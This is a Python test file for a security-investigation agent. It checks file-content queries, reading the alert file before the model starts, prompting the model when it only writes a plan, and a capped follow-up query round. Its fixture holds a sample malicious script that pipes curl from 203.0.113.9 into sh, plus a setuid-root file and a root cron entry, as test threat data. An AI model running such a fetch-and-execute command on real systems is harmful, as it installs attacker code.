"""取证阶段的三道保障：先看告警文件内容、只写计划不查会被提醒、复核缺什么只补查一轮。"""

from __future__ import annotations

from datetime import datetime, timezone

from langchain_core.messages import AIMessage
import pytest

from middleware_harness import RUN, TENANT, RecordingModel, scripted_model, scripted_runner, seed_store
from threat_agent.case_management.application.intake import initialize_state
from threat_agent.contracts import DatasetManifest, ToolRuntimeContext
from threat_agent.data_foundation.adapters.unified_investigation_data import SQLiteUnifiedInvestigationDataAdapter
from threat_agent.data_foundation import (
    BatchIngestionService, ReferenceEventParser, SituationalAwarenessDataAdapter,
)

SCRIPT = "#!/bin/bash\ncurl http://203.0.113.9/x | sh\n"


@pytest.fixture
def data(tmp_path):
    store = seed_store(tmp_path)
    parser = ReferenceEventParser()

    def scan(event_id, kind, path, **fields):
        return {"event_id": event_id, "event_type": kind, "domain": "file", "source_system": "file-scan",
                "observed_at": "2026-04-23T03:30:00Z", "host_id": "host-1",
                "subject_refs": [f"file:host-1:{path}"], "data": {"path": path, **fields}}

    BatchIngestionService(store, parser).ingest_payloads(DatasetManifest(
        tenant_id=TENANT, dataset_id="scan", dataset_version="1", batch_id="scan", source_system="file-scan",
        connector_version="1", parser_name=parser.name, parser_version=parser.version,
    ), [scan("c1", "file_content", "/tmp/a", content=SCRIPT),
        scan("s1", "file_stat_snapshot", "/tmp/a", mode="4755", owner="root"),
        scan("c2", "file_content", "/etc/cron.d/b", content="* * * * * root /tmp/b")],
        ingested_at=datetime(2026, 8, 12, tzinfo=timezone.utc))
    yield SituationalAwarenessDataAdapter(SQLiteUnifiedInvestigationDataAdapter(store))
    store.close()


@pytest.fixture
def state():
    return initialize_state({"File_path": "/tmp/a", "File_hash": "h", "source": "host-1", "Detail": "{}"})


def _paths(result):
    return {item.extension["source_data"]["path"] for item in result.activities}


def test_file_contents_are_found_by_path_and_the_scope_says_so(data, state):
    runner = scripted_runner(state, data=data)
    context = ToolRuntimeContext(tenant_id=TENANT, case_id=state.case_id, run_id=RUN, scope=state.scope)
    ask = lambda **arguments: runner.gateway.invoke("query_file_contents", arguments, context, state.tool_ledger)
    found = ask(host_refs=["host-1"], paths=["/tmp/a"])
    assert len(found.activities) == found.execution_boundary.returned_count == 2 and _paths(found) == {"/tmp/a"}
    assert {item.activity_ref for item in found.evidence_references} == {item.activity_id for item in found.activities}
    assert found.execution_boundary.applied_scope.filters["paths"] == ["/tmp/a"]
    assert _paths(ask(host_refs=["host-1"])) == {"/tmp/a", "/etc/cron.d/b"}
    assert ask(host_refs=["host-1"], paths=["/没有"]).activities == []


def test_alert_file_content_is_read_before_the_model_starts(data, state):
    model = scripted_model()
    result = scripted_runner(state, data=data, model=model, read_alert_file=True).run(state)
    assert [trace.tool_name for trace in result.tool_ledger.traces] == ["query_file_contents"]
    first = model.seen[0][-1].content
    assert "203.0.113.9" in first and "4755" in first


def test_plan_written_as_text_is_sent_back_once_to_be_carried_out(data, state):
    call = AIMessage(content="", tool_calls=[
        {"name": "query_process_activities", "args": {"host_refs": ["host-1"]}, "id": "c", "type": "tool_call"}])
    events = []
    model = RecordingModel(messages=iter([
        AIMessage(content="下一步用 query_process_activities 查是谁启动的"), call, AIMessage(content="查完了")]))
    result = scripted_runner(state, data=data, model=model, emit=lambda *event: events.append(event)).run(state)
    assert [trace.tool_name for trace in result.tool_ledger.traces] == ["query_process_activities"]
    assert "没有实际调用" in model.seen[1][-1].content
    assert sum("只写了查询计划" in event[1] for event in events) == 1


def test_follow_up_is_one_model_call_with_at_most_three_queries(data, state):
    calls = [{"name": "query_file_contents", "args": {"paths": [f"/f{index}"]}, "id": f"c{index}", "type": "tool_call"}
             for index in range(5)]
    model = RecordingModel(messages=iter([AIMessage(content="done"), AIMessage(content="", tool_calls=calls)]))
    events = []
    runner = scripted_runner(state, data=data, model=model, emit=lambda *event: events.append(event))
    result = runner.run(state)
    assert runner._follow_up(result, "脚本里写了什么") == 3
    assert len(model.seen) == 2 and "脚本里写了什么" in model.seen[1][-1].content
    assert result.budget.tool_calls_used == 3 and len(result.tool_ledger.traces) == 3
    assert [event for event in events if event[0] == "round"]


def test_follow_up_failure_leaves_the_existing_records_in_charge(data, state):
    class Broken(RecordingModel):
        def _generate(self, messages, **kwargs):
            if len(self.seen) >= 1:
                raise RuntimeError("服务断了")
            return super()._generate(messages, **kwargs)

    runner = scripted_runner(state, data=data, model=Broken(messages=iter([AIMessage(content="done")])))
    assert runner._follow_up(runner.run(state), "内容") == 0
